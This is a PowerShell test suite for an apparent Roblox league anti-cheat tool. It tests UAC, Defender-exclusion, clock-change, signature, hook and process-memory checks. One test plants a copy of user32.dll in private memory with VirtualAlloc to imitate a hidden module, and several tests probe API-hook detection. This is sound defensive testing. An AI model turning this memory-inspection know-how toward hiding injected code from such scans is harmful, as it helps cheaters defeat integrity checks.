T executed result 'the result block still names no flag ID (the report check reads the first mention of an ID)' { Add-InvalidReason 'x'; (@(Get-ResultBlockLines) -join ' ') -notmatch 'F-\d{4}' }
T executed result 'FINAL_OUTCOME and the top of flags.txt carry the same label' {
    Add-Finding 'RULE' 'Display' 'two displays' 'd'; $w = Join-Path $sandbox 'lab'; New-Item -ItemType Directory $w -Force | Out-Null
    Set-Content (Join-Path $w 'FINAL_OUTCOME.txt') @(Get-FinalOutcomeLines); Set-Content (Join-Path $w 'flags.txt') (@(Get-ResultBlockLines) + 'body')
    $a = (Get-Content (Join-Path $w 'FINAL_OUTCOME.txt'))[0]; $b = (Get-Content (Join-Path $w 'flags.txt'))[0]
    ($a -replace '^ FINAL OUTCOME: ', '') -eq ($b -replace '^ RESULT: ', '') }

# ---- Roblox rules ----
T static roblox 'at DONE a closed Roblox marks the run invalid and restart-required' { $source -match "(?s)Add-InvalidReason 'Roblox was not open when the player typed DONE.*?RunMustRestart = \`$true" }
T executed roblox 'a Roblox session change during the match is a recorded INVALID reason' { Add-InvalidReason 'Roblox was closed, crashed or reopened during the match'; (Outcome) -eq 'INVALID' -and ($global:TestCustody -join ' ') -match 'RUN MARKED INVALID' }

# ---- silent steps ----
function Step-Spy([string]$name) { Set-Item "function:script:Step-$name-OnCamera" ([scriptblock]::Create("`$global:CameraShown += '$name'")) }
T executed silent 'UAC as expected: nothing is shown and what was read is recorded' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Get-UacState { [PSCustomObject]@{ Ok = $true; Text = 'EnableLUA=1; ConsentPromptBehaviorAdmin=5; PromptOnSecureDesktop=0'; AsExpected = $true } }
    function Step-UAC-OnCamera { $global:CameraShown += 'UAC' }
    Step-UAC; $global:CameraShown.Count -eq 0 -and ($global:TestCustody -join ' ') -match 'Silent check: UAC level \(start\) :: as expected' }
T executed silent 'UAC not as expected or unreadable: shown on camera' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Step-UAC-OnCamera { $global:CameraShown += 'UAC' }
    function Get-UacState { [PSCustomObject]@{ Ok = $true; Text = 't'; AsExpected = $false } }; Step-UAC
    function Get-UacState { [PSCustomObject]@{ Ok = $false; Text = 'could not be read'; AsExpected = $false } }; Step-UAC
    $global:CameraShown.Count -eq 2 }
T executed silent 'UAC at the end: unchanged is silent, changed is shown and flagged' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Step-UAC-OnCamera { $global:CameraShown += 'UAC' }
    function Get-UacState { [PSCustomObject]@{ Ok = $true; Text = 'A'; AsExpected = $true } }; Step-UAC; Step-UAC -Repeat; $quiet = ($global:CameraShown.Count -eq 0)
    function Get-UacState { [PSCustomObject]@{ Ok = $true; Text = 'B'; AsExpected = $false } }; Step-UAC -Repeat
    $quiet -and $global:CameraShown.Count -eq 1 -and @($global:Findings | Where-Object { $_.Title -match 'UAC level was different' }).Count -eq 1 }
T executed silent 'Defender exclusions: none found is silent; exclusions or an unreadable key are shown' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Step-RegeditExclusions-OnCamera { $global:CameraShown += 'R' }
    function Get-DefenderExclusionState { [PSCustomObject]@{ Ok = $true; Total = 0; Text = 'none' } }; Step-RegeditExclusions; $a = $global:CameraShown.Count
    function Get-DefenderExclusionState { [PSCustomObject]@{ Ok = $true; Total = 2; Text = 'Paths 2' } }; Step-RegeditExclusions; $b = $global:CameraShown.Count
    function Get-DefenderExclusionState { [PSCustomObject]@{ Ok = $false; Total = 0; Text = 'Paths not readable' } }; Step-RegeditExclusions; $c = $global:CameraShown.Count
    $a -eq 0 -and $b -eq 1 -and $c -eq 2 }
T executed silent 'Defender exclusions added during the match are flagged and shown at the end' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Step-RegeditExclusions-OnCamera { $global:CameraShown += 'R' }
    function Get-DefenderExclusionState { [PSCustomObject]@{ Ok = $true; Total = 0; Text = 'none' } }; Step-RegeditExclusions
    function Get-DefenderExclusionState { [PSCustomObject]@{ Ok = $true; Total = 1; Text = 'Paths 1 | Paths: C:\cheat' } }; Step-RegeditExclusions -Repeat
    $global:CameraShown.Count -eq 1 -and @($global:Findings | Where-Object { $_.Title -match 'exclusions were different' }).Count -eq 1 }
T executed silent 'Core isolation: all on is silent, anything else is shown' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Step-CoreIsolation-OnCamera { $global:CameraShown += 'C' }
    function Get-CoreIsolationState { [PSCustomObject]@{ Ok = $true; Text = 'all on' } }; Step-CoreIsolation; $a = $global:CameraShown.Count
    function Get-CoreIsolationState { [PSCustomObject]@{ Ok = $false; Text = 'stack off' } }; Step-CoreIsolation
    $a -eq 0 -and $global:CameraShown.Count -eq 1 }
T executed silent 'virtual desktops at the end: one is silent, unreadable or several are shown' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    $global:CameraShown = @(); function Step-DesktopCheck-OnCamera { $global:CameraShown += 'D' }
    function Get-VirtualDesktopCount { 1 }; Step-DesktopCheck; $a = $global:CameraShown.Count
    function Get-VirtualDesktopCount { $null }; Step-DesktopCheck
    function Get-VirtualDesktopCount { 2 }; Step-DesktopCheck
    $a -eq 0 -and $global:CameraShown.Count -eq 2 }
T executed silent 'the silent-checks report lists every check with its result' { foreach ($n in 'Step-UAC','Step-RegeditExclusions','Step-CoreIsolation','Step-DesktopCheck','Add-SilentCheck','Write-SilentChecksReport') { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq $n }).Extent.Text)) }; 
    function Get-UacState { [PSCustomObject]@{ Ok = $true; Text = 'EnableLUA=1'; AsExpected = $true } }; Step-UAC
    $w = Join-Path $sandbox 'sil'; New-Item -ItemType Directory $w -Force | Out-Null; Write-SilentChecksReport $w
    $t = (Get-Content (Join-Path $w '00_SILENT_CHECKS.txt')) -join "`n"; $t -match 'UAC level \(start\)\s+as expected' -and $t -match 'EnableLUA=1' }
T executed silent 'the end repeat has no Autoruns and no hotkey step; set-up keeps both' {
    $log = New-Object System.Collections.ArrayList
    foreach ($n in 'TrayIcons','Autoruns','DeviceManager','UAC','RegeditExclusions','Folders','CoreIsolation','Hotkeys','UnnecessarySoftwareCheck','ProxyLock','JoinGame','DesktopCheck') { Set-Item "function:local:Step-$n" ([scriptblock]::Create("[void]`$log.Add('$n')")) }
    $tier = '2'; Invoke-BeforeLaunching; $a = $log -join ','; $log.Clear(); Invoke-BeforeLaunching -Repeat; $b = $log -join ','
    $a -match 'Autoruns' -and $a -match 'Hotkeys' -and $b -notmatch 'Autoruns' -and $b -notmatch 'Hotkeys' -and $b -notmatch 'CoreIsolation' }
T executed silent 'Tier 3 keeps the Device Manager step at the end' {
    $log = New-Object System.Collections.ArrayList
    foreach ($n in 'TrayIcons','Autoruns','DeviceManager','UAC','RegeditExclusions','Folders','CoreIsolation','Hotkeys','UnnecessarySoftwareCheck','ProxyLock','JoinGame','DesktopCheck') { Set-Item "function:local:Step-$n" ([scriptblock]::Create("[void]`$log.Add('$n')")) }
    $tier = '3'; Invoke-BeforeLaunching -Repeat; ($log -join ',') -match 'DeviceManager' }
T static silent 'the running programs are shown once in every tier, and once more only when staff ask for it' { $source -match '(?m)^\s*Show-ReopenWarning\r?\n\s*Step-ProgramsLook\r?$' -and $source -match "elseif \(\`$tier -eq '1' -and -not \`$Repeat\) \{ Step-ProgramsLook \}" -and $source -match "if \(Test-OnCamera 'TaskManager'\) \{ Step-TaskManager \}" }

# ---- bug fixes ----
T executed bugs 'virtual desktop count is found when the first key has no value' {
    $global:NativeOk = $false; function Test-Path { $true }
    function Get-ItemProperty { param($LiteralPath, $ErrorAction) if ($LiteralPath -like '*SessionInfo*') { return [PSCustomObject]@{ Other = 1 } }; return [PSCustomObject]@{ VirtualDesktopIDs = [byte[]](1..32) } }
    (Get-VirtualDesktopCount) -eq 2 }
T executed bugs 'Windows keeps no list with one virtual desktop, so a place without the list means one; no place at all means not known' {
    $global:NativeOk = $false; function Test-Path { $true }; function Get-ItemProperty { param($LiteralPath, $ErrorAction) [PSCustomObject]@{ Other = 1 } }; $one = Get-VirtualDesktopCount
    function Test-Path { $false }; $one -eq 1 -and $null -eq (Get-VirtualDesktopCount) }
T executed bugs 'firewall: "no matching rules" means zero rules, not a failed read' {
    function Get-NetFirewallRule { throw (New-Object System.Management.Automation.ErrorRecord ((New-Object Exception 'No matching MSFT_NetFirewallRule objects found by CIM query'), 'CmdletizationQuery_NotFound,Get-NetFirewallRule', 'ObjectNotFound', $null)) }
    Scan-FirewallRules 'T'; $n = $global:TestNotes -join ' '
    $n -match '0 enabled outbound block rule\(s\) read' -and $n -notmatch 'could not read' }
T executed bugs 'firewall: a real read error is still reported as a failure' {
    function Get-NetFirewallRule { throw 'Access is denied' }
    Scan-FirewallRules 'T'; ($global:TestNotes -join ' ') -match 'could not read the rules: Access is denied' }
T executed bugs 'finding info: cached answer is identical to the uncached one' {
    Add-Finding 'CHECK' 'Windows Defender' 'Windows Defender detected a threat (event 1116)' 'x'; $f = $global:Findings[0]
    $a = Get-FindingInfoUncached $f; $b = Get-FindingInfo $f; $c = Get-FindingInfo $f
    $a.Cat -eq $b.Cat -and $a.Pri -eq $b.Pri -and [object]::ReferenceEquals($b, $c) }
T executed bugs 'finding info: two different findings never share a cached answer' {
    Add-Finding 'CHECK' 'Windows Defender' 'Windows Defender detected a threat (event 1116)' 'x'; Add-Finding 'CHECK' 'Network' 'A completely different observation about something else' 'y'
    $a = Get-FindingInfo $global:Findings[0]; $b = Get-FindingInfo $global:Findings[1]; $a.Cat -ne $b.Cat -or $a.Meaning -ne $b.Meaning }
T executed bugs 'evidence index shows the same class as the rest of the report; a driver name alone is a lead and never "Possible"' {
    Add-Finding 'CHECK' 'Drivers' 'A driver matches the vulnerable/abused-driver name list' 'x'; $f = $global:Findings[0]
    (Get-ClassFor $f 'Investigative lead') -ceq 'Investigative Lead' -and $source -match [regex]::Escape('(Get-ClassFor $r.F $r.Class), $r.F.Title))') }
T static bugs 'the regex cache is raised so the flag catalog is not recompiled on every lookup' { $source -match '\[regex\]::CacheSize = 800' }
T static speed 'zip entries use Fastest or NoCompression, never Optimal' { $source -notmatch 'CompressionLevel\]::Optimal' }
T static speed 'every sealing phase is timed in the custody record' { @([regex]::Matches($source, "Mark-Phase '")).Count -ge 15 }
T static reinstall 'the script downloads the installer, checks the Roblox signature, and falls back to the browser' { $f = ($funcAsts | Where-Object Name -eq 'Start-AutoRobloxInstall').Extent.Text; $f.IndexOf('Test-RobloxInstaller -Path') -gt 0 -and $f.IndexOf('Test-RobloxInstaller -Path') -lt $f.IndexOf('Start-AsPlayer') -and $source -match 'if \(-not \$auto\)' -and $source -notmatch 'Invoke-WebRequest -Uri' }

T executed flags 'START HERE separates rule breaks and possible cheat types from reviewable leads, names no flag ID' {
    Add-Finding 'RULE' 'Display' 'two displays' 'd'; Add-Finding 'CHECK' 'Drivers' 'A driver matches the vulnerable/abused-driver name list' 'x'; Add-Finding 'CHECK' 'Software' 'Hotkey software is running' 'y'
    $rows = @($global:Findings | ForEach-Object { $i = Get-FindingInfo $_; [PSCustomObject]@{ F = $_; I = $i; Class = (Get-Classification $_ $i) } })
    $t = @(Get-FlagsStartHere $rows) -join "`n"
    $t -match 'START HERE' -and $t -match '1\. Look at first: 2 flag' -and $t -match 'flag 1: League rule' -and $t -match 'flag 2: Investigative Lead - A driver matches' -and $t -match 'None of these is proof' -and $t -notmatch 'F-\d{4}' }
T executed flags 'START HERE with no flags says so with zero counts' { $t = @(Get-FlagsStartHere @()) -join "`n"; $t -match 'Look at first: 0 flag' -and $t -match 'Background only: 0' }
T executed bugs 'Nearby Sharing settings that were read count as Completed, not Failed' { (Get-StateFromText 'read 3 setting value(s): NearShareChannelUserAuthzPolicy = 0; RomeSdkChannelUserAuthzPolicy = 1') -eq 'Completed' -and (Get-StateFromText 'NearShareChannelUserAuthzPolicy = 0; RomeSdkChannelUserAuthzPolicy = 1') -eq 'Failed' }

# ===================== V12.3.5: programs, clock, memory and hook checks =====================
foreach ($n in '$global:SpareDiscord', '$global:ToolStrongRx', '$global:ToolWeakRx', '$global:ToolWeakCoreRx', '$global:MacroRx', '$global:TrustRules', '$global:GameModuleSignerRx', '$global:AllowedVpnVendors', '$global:AllowedVpnSigners', '$global:VpnPartSigners', '$global:PseudoProcs', '$global:CoreWindowsNames', '$global:SoftwareClasses', '$global:HookMaxPerModule', '$global:UsedCommands', '$global:HelperBuild') { Import-Assignment $n }
$realPs = $null; if ($env:OS -eq 'Windows_NT') { $realPs = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe' }
$helperBlocks = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Add-HelperType' }, $true) | ForEach-Object {
    # the code stands right behind the command, or in a variable that is filled above it
    $he = $_.CommandElements[1]; if ($he -is [System.Management.Automation.Language.VariableExpressionAst]) { [string]@($ast.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.AssignmentStatementAst] -and $_.Left.Extent.Text -eq $he.Extent.Text })[0].Right.Expression.Value } else { [string]$he.Value } })
T static native 'all eight helper classes carry the same build text, so a window used by another version is recognised' {
    $b = @($helperBlocks | ForEach-Object { [regex]::Matches($_, 'public const string Build = "([^"]+)"') } | ForEach-Object { $_.Groups[1].Value })
    $b.Count -eq 8 -and $source -match "'RecHooks', 'RecClose', 'RecPci' \|" -and @($b | Select-Object -Unique).Count -eq 1 -and $b[0] -eq $global:HelperBuild -and $source -notmatch 'Add-Type -TypeDefinition @' }
T static native 'the helper code only uses C# that Windows PowerShell can compile' { @($helperBlocks | Where-Object { $_ -match '\bout var\b|\?\.\w|\$"|=> *\{? *$' -or $_ -match '\bnameof\(' }).Count -eq 0 }
if ($realPs -and (Test-Path -LiteralPath $realPs)) {
    # runs in its own Windows PowerShell, so these classes do not stay behind in the window that runs the tests
    T executed native 'Windows PowerShell compiles every helper, also when the TEMP folder name is Cyrillic or missing, and finds nothing wrong in a clean program' {
        $dir = Join-Path $sandbox 'native'; New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $k = 0; foreach ($h in $helperBlocks) { [IO.File]::WriteAllText((Join-Path $dir ('h{0}.cs' -f $k++)), $h) }
        $fn = ($top | Where-Object { $_.Name -eq 'Add-HelperType' }).Extent.Text
        [IO.File]::WriteAllText((Join-Path $dir 'run.ps1'), $fn + "`n" + @'
$ErrorActionPreference = 'Stop'
$bad = Join-Path $PSScriptRoot (([char]0x442 + [char]0x435 + [char]0x43C + [char]0x43F) -join ''); $null = New-Item -ItemType Directory -Path $bad -Force
$k = 0; foreach ($f in (Get-ChildItem -LiteralPath $PSScriptRoot -Filter 'h*.cs' | Sort-Object Name)) {
    $set = $(if ($k++ % 2) { $bad } else { Join-Path $PSScriptRoot 'no-such-folder' }); $env:TEMP = $set; $env:TMP = $set
    Add-HelperType ([IO.File]::ReadAllText($f.FullName)); if ($env:TEMP -ne $set -or $env:TMP -ne $set) { 'TEMP was not put back' }
}
'builds=' + (@('RecNative', 'RecForensic', 'RecMouse', 'RecMem', 'RecIntegrity', 'RecHooks', 'RecClose', 'RecPci' | ForEach-Object { [string]($_ -as [type])::Build } | Select-Object -Unique) -join ',')
$psi = New-Object Diagnostics.ProcessStartInfo ((Get-Process -Id $PID).Path), '-NoProfile -Command "Add-Type -AssemblyName System.Windows.Forms; Start-Sleep 40"'; $psi.CreateNoWindow = $true; $psi.UseShellExecute = $false
$p = [Diagnostics.Process]::Start($psi)
try {
    for ($i = 0; $i -lt 60; $i++) { Start-Sleep -Milliseconds 250; $m = [RecIntegrity]::Modules($p.Id); if (@($m | Where-Object { $_ -match '\|user32\.dll\|' }).Count -and $i -gt 6) { break } }
    'modules=' + @($m).Count
    $names = [string[]]@($m | ForEach-Object { $_.Split('|')[1] }); $bases = [long[]]@($m | ForEach-Object { [Convert]::ToInt64($_.Split('|')[2], 16) }); $sizes = [long[]]@($m | ForEach-Object { [long]$_.Split('|')[3] })
    foreach ($l in [RecHooks]::Scan($p.Id, [string[]]('ntdll.dll', 'kernel32.dll', 'user32.dll', 'nosuchfile.dll'), 6000, 12000, $names, $bases)) { if ($l -like 'S|*') { 'scan=' + $l } elseif ($l -like 'H|*') { 'DIFFERS=' + $l } }
    'hooks=' + ([RecIntegrity]::Hooks($p.Id, [string[]]('ntdll.dll!NtOpenProcess', 'user32.dll!GetAsyncKeyState'), $names, $bases) -join ';')
    foreach ($l in [RecIntegrity]::CodeDigests($p.Id, [string[]]('ntdll.dll', 'user32.dll'), $names, $bases, $sizes)) { $f = $l.Split('|'); 'digest=' + $f[1] + ',' + ($f[2] -eq $f[3]) }
    'regions=' + [RecIntegrity]::Regions($p.Id)[0]
    # a program file placed in private memory by hand, the way a hidden program is: it has to be found, with the stamp and size of the file it came from
    Add-HelperType 'using System; using System.Runtime.InteropServices; public static class TestVa { [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, IntPtr n, uint t, uint p); }'
    $u = Join-Path $env:WINDIR 'System32\user32.dll'; $raw = [IO.File]::ReadAllBytes($u); $va = [TestVa]::VirtualAlloc([IntPtr]::Zero, [IntPtr]0x10000, 0x3000, 4); [Runtime.InteropServices.Marshal]::Copy($raw, 0, $va, 4096)
    $d = [RecForensic]::DeepScan($PID, (Get-Process -Id $PID).Path).Split('|'); 'copy=' + $d.Count + ',' + $d[5] + ',' + $d[6] + ',' + (@($d[9].Split(',')) -contains ($va.ToInt64().ToString('X') + ';' + [RecForensic]::FileHeader($u))) + ',' + ([RecForensic]::FileHeader('C:\no\file.dll') -eq '')
} finally { try { $p.Kill() } catch {} }
'@)
        $o = @(& $realPs -NoProfile -ExecutionPolicy Bypass -File (Join-Path $dir 'run.ps1')) -join "`n"
        $good = $o -match "builds=$([regex]::Escape($global:HelperBuild))(\n|$)" -and $o -notmatch 'TEMP was not put back|DIFFERS=' -and $o -match 'scan=S\|ntdll\.dll\|(\d+)\|(\d{3,})\|0\|' -and $o -match 'scan=S\|nosuchfile\.dll\|0\|0\|0\|0\|0\|1\|' -and $o -match 'hooks=S\|2\|0\|0' -and $o -match 'digest=ntdll\.dll,True' -and $o -match 'digest=user32\.dll,True' -and $o -match 'regions=S\|\d{2,}\|' -and $o -match 'copy=10,IMAGE,MATCH,True,True'
        if ($good) { $true } else { $o } }
}
T executed native 'a memory or hook check that read nothing is a failed check, never a clean one' {
    $a = ConvertFrom-RegionLines @('S|0|0|0|0|0|0|0|0'); $b = ConvertFrom-HookLines @('S|0|0|5'); $c = ConvertFrom-ExpandedHookLines @('S|ntdll.dll|0|0|0|0|0|2|0|0', 'T|5|0|1|0'); $d = ConvertFrom-RegionLines @('S|812|3|1|0|0|0|0|2')
    -not $a.Ok -and $a.Err -and -not $b.Ok -and -not $c.Ok -and $c.Err -and $d.Ok -and $d.Unreadable -eq 2 }
T executed native 'a Windows file the game has not loaded is not missing coverage; an unreadable one is' {
    $x = ConvertFrom-ExpandedHookLines @('S|ntdll.dll|2500|2490|0|0|0|0|0|10', 'S|d3d11.dll|0|0|0|0|0|1|0|0', 'T|10|0|2|1'); $y = ConvertFrom-ExpandedHookLines @('S|ntdll.dll|2500|2490|0|0|0|0|0|10', 'S|user32.dll|0|0|0|0|0|2|0|0', 'T|10|0|2|1')
    $a = Get-HookCoverage $x @('ntdll.dll', 'd3d11.dll'); $b = Get-HookCoverage $y @('ntdll.dll', 'user32.dll')
    $a.Complete -and @($a.Unsupported).Count -eq 2 -and -not $b.Complete -and ($b.Incomplete -join ' ') -match 'user32' }
$hookMods = @([PSCustomObject]@{ Name = 'RobloxPlayerBeta.dll'; Path = 'C:\Users\a\AppData\Local\Roblox\Versions\version-1\RobloxPlayerBeta.dll'; Base = 0x1000; Size = 0x1000 }, [PSCustomObject]@{ Name = 'overlay.dll'; Path = 'C:\Program Files\Some Overlay\overlay.dll'; Base = 0x3000; Size = 0x1000 }, [PSCustomObject]@{ Name = 'zz.dll'; Path = 'C:\Users\a\AppData\Local\zz\zz.dll'; Base = 0x5000; Size = 0x1000 })
function New-HookRow([string]$kind, $target) { [PSCustomObject]@{ Module = 'user32.dll'; Function = 'GetAsyncKeyState'; Kind = $kind; Target = $target; Text = 't'; Address = '0'; LocalHex = ''; RemoteHex = '' } }
T executed native 'where a redirected function leads decides what it means' {
    $sig = { param($p) if ($p -like '*RobloxPlayerBeta.dll') { [PSCustomObject]@{ Status = 'Valid'; Cn = 'Roblox Corporation' } } elseif ($p -like '*overlay.dll') { [PSCustomObject]@{ Status = 'Valid'; Cn = 'NVIDIA Corporation' } } else { [PSCustomObject]@{ Status = 'NotSigned'; Cn = $null } } }
    $own = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x1010) $hookMods $sig; $ovl = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x3010) $hookMods $sig; $bad = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x5010) $hookMods $sig
    $none = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x9999) $hookMods $sig; $chg = Get-HookAssessment (New-HookRow 'Changed' $null) $hookMods $sig; $nolist = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x9999) @() $sig
    -not $own.Flag -and -not $ovl.Flag -and $bad.Flag -and $bad.Direct -and $none.Flag -and $none.Marker -and -not $chg.Flag -and -not $nolist.Flag }
T executed native 'a file that only copies the Roblox name or folder is not taken for Roblox''s own protection' {
    $a = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x1010) $hookMods { param($p) [PSCustomObject]@{ Status = 'Valid'; Cn = 'Some Other Ltd' } }
    $b = Get-HookAssessment (New-HookRow 'JumpAbsolute' 0x1010) $hookMods { param($p) [PSCustomObject]@{ Status = 'NotSigned'; Cn = $null } }
    $a.Flag -and $a.Direct -and $b.Flag -and $b.Direct }
T executed programs 'the program is found in a command line, quoted or not, with spaces and with arguments' {
    (Get-ProgramFromCommand '"C:\Program Files\A B\x.exe" -start "y.exe"') -eq 'C:\Program Files\A B\x.exe' -and (Get-ProgramFromCommand 'C:\Program Files\A B\x.exe /min') -eq 'C:\Program Files\A B\x.exe' -and (Get-ProgramFromCommand 'D:\t\macro.ahk') -eq 'D:\t\macro.ahk' -and (Get-ProgramFromCommand '') -eq '' }
T executed programs 'the company name is read from a certificate also when it holds a comma or quotes' {
    (Get-CertName 'CN="Open Source Developer, Hugh Bailey", O=x') -eq 'Open Source Developer, Hugh Bailey' -and (Get-CertName 'CN=Valve Corp., O=Valve Corp., L=Bellevue') -eq 'Valve Corp.' -and $null -eq (Get-CertName 'O=Only Org') }
T executed programs 'a tool name is still recognised with a version, a number or a word like setup behind it' {
    (Test-ToolName 'cheatengine-x86_64.exe') -and (Test-ToolName 'Cheat Engine 7.5 (1).exe') -and (Test-MacroName 'AutoHotkey64.exe') -and -not (Test-ToolName 'explorer.exe') -and -not (Test-ToolName 'RobloxPlayerBeta.exe') -and -not (Test-MacroName 'notepad.exe') }
T executed programs 'Discord, Steam and a recorder are known by maker on any drive, and a copy without that maker is not' {
    function Get-SigInfo($p) { if ($p -match 'fake') { [PSCustomObject]@{ Status = 'NotSigned'; Cn = $null; Publisher = $null } } else { [PSCustomObject]@{ Status = 'Valid'; Cn = 'Discord Inc.'; Publisher = 'CN=Discord Inc., O=Discord Inc.' } } }
    $ok = Get-ProcVerdict 'Discord.exe' 'C:\Users\a\AppData\Local\Discord\app-1.0.9\Discord.exe'; $bad = Get-ProcVerdict 'Discord.exe' 'C:\Users\a\AppData\Local\fake\Discord.exe'
    $ok.Class -eq 'Discord' -and $ok.Verified -and $ok.Spare -and $bad.Mismatch -and -not $bad.Verified }
T executed programs 'the signature read while a program ran is used, and a file swapped afterwards is reported' {
    foreach ($f in 'Get-ProcessAuditEvents', 'Report-OverlayLine', 'Report-HandleHit', 'Report-ListenEntry') { Set-Item "function:local:$f" { } }
    function Get-SigInfo($p) { [PSCustomObject]@{ Status = 'Valid'; Cn = 'Good Company'; Publisher = 'CN=Good Company' } }
    $global:SnapStart = $null; $global:GuardLog = @([PSCustomObject]@{ Kind = 'PROC'; Time = (Get-Date).AddMinutes(-1); PID = 4321; PPID = 1; Name = 'tool.exe'; Path = 'C:\Users\a\AppData\Local\t\tool.exe'; Detail = ''; Sig = 'NotSigned'; Signer = ''; Sha256 = 'aa' })
    Convert-GuardLog; $t = @($global:Findings | ForEach-Object { $_.Title }) -join '|'; $t -match 'A program file was replaced after the program ran' }
function New-ClockEvent([string]$new, [string]$old, [string]$by, [string]$oldName, [datetime]$at) {
    $e = [PSCustomObject]@{ TimeCreated = $at; X = "<Event><EventData><Data Name='NewTime'>$new</Data><Data Name='$oldName'>$old</Data><Data Name='Reason'>1</Data><Data Name='ProcessName'>$by</Data></EventData></Event>" }
    $e | Add-Member ScriptMethod ToXml { $this.X }; $e }
T executed clock 'a clock change by a program during the run is flagged; the same change seen in two logs counts once' {
    $at = Get-Date; $n = $at.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.0000000Z'); $o = $at.AddHours(-2).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.0000000Z')
    $script:ck = @(New-ClockEvent $n $o 'C:\Windows\System32\cmd.exe' 'OldTime' $at); $script:ck2 = @(New-ClockEvent $n $o 'C:\Windows\System32\cmd.exe' 'PreviousTime' $at)
    function Read-Events($f) { if ($f.LogName -eq 'System') { $script:ck } else { $script:ck2 } }
    Get-TimeChangeFacts; @($global:Findings).Count -eq 1 -and $global:Findings[0].Title -match 'changed by 60 seconds or more during the session' }
T executed clock 'the Windows time service correcting the clock is not called tampering' {
    $at = Get-Date; $n = $at.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.0000000Z'); $o = $at.AddHours(-2).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.0000000Z')
    $script:ck = @(New-ClockEvent $n $o 'C:\Windows\System32\svchost.exe' 'OldTime' $at); function Read-Events($f) { if ($f.LogName -eq 'System') { $script:ck } }
    Get-TimeChangeFacts; @($global:Findings).Count -eq 1 -and $global:Findings[0].Title -match 'Windows corrected' -and $global:Findings[0].Area -eq 'Clock' }
T static session 'every command the script calls is on the protected list' {
    $mine = @{}; foreach ($f in $funcAsts) { $mine[$f.Name] = 1 }
    $all = @(foreach ($t in $ast, $libTree) { $t.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true) | ForEach-Object { $_.GetCommandName() } }) | Where-Object { $_ -match '^[A-Z][a-z]+-[A-Za-z]+$' } | Select-Object -Unique
    $libFn = @{}; foreach ($f in $libTree.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true)) { $libFn[$f.Name] = 1 }
    $list = -split $global:UsedCommands; $miss = @($all | Where-Object { -not $mine[$_] -and -not $libFn[$_] -and $list -notcontains $_ }); if ($miss.Count) { $miss -join ', ' } else { $true } }
T static session 'the player''s window is put back in every way a run can end' { @([regex]::Matches($source, '(?m)^\s+Restore-PlayerWindow\s*$')).Count -ge 3 -and $source -match '(?s)\} finally \{.{0,6000}Restore-PlayerWindow' }

# ===================== the background scans (their library is loaded the way a background window loads it) =====================
foreach ($n in '$global:ToolStrongRx', '$global:ToolWeakRx', '$global:ToolWeakCoreRx', '$global:MacroRx', '$global:DevToolRx', '$global:CleanerRx', '$global:NetToolRx', '$global:OfficialLaunchRx', '$global:AbusedDrivers', '$global:ToolDrivers', '$global:SharedFunctions', '$global:FFlagPrefixRx', '$global:RobloxAllowedFlags') { Import-Assignment $n }
$lib = [scriptblock]::Create($libText)      # inside a test: . $lib, then New-LibContext, then stand-ins for single functions
function New-LibContext([hashtable]$More = @{}) {
    $global:FBag = New-Object System.Collections.ArrayList; $global:FSeen = @{}; $global:FSigCache = @{}; $global:FPkgRoots = $null; $global:FUserFileList = $null; $global:FWinOwned = @{}; $global:FHeldSeconds = 0.0; $global:FHoldForRoblox = $false
    $global:FCtx = @{ ToolStrongRx = $global:ToolStrongRx; ToolWeakRx = $global:ToolWeakRx; DevToolRx = $global:DevToolRx; MacroRx = $global:MacroRx; AbusedDrivers = @($global:AbusedDrivers); ToolDrivers = @($global:ToolDrivers); ExtraVuln = @(); SessionStart = (Get-Date).AddMinutes(-30); UserFolders = @('C:\Users\a\Downloads'); RobloxFolders = @(); ScanMode = 'Balanced'; KnownBadHashes = @{} }
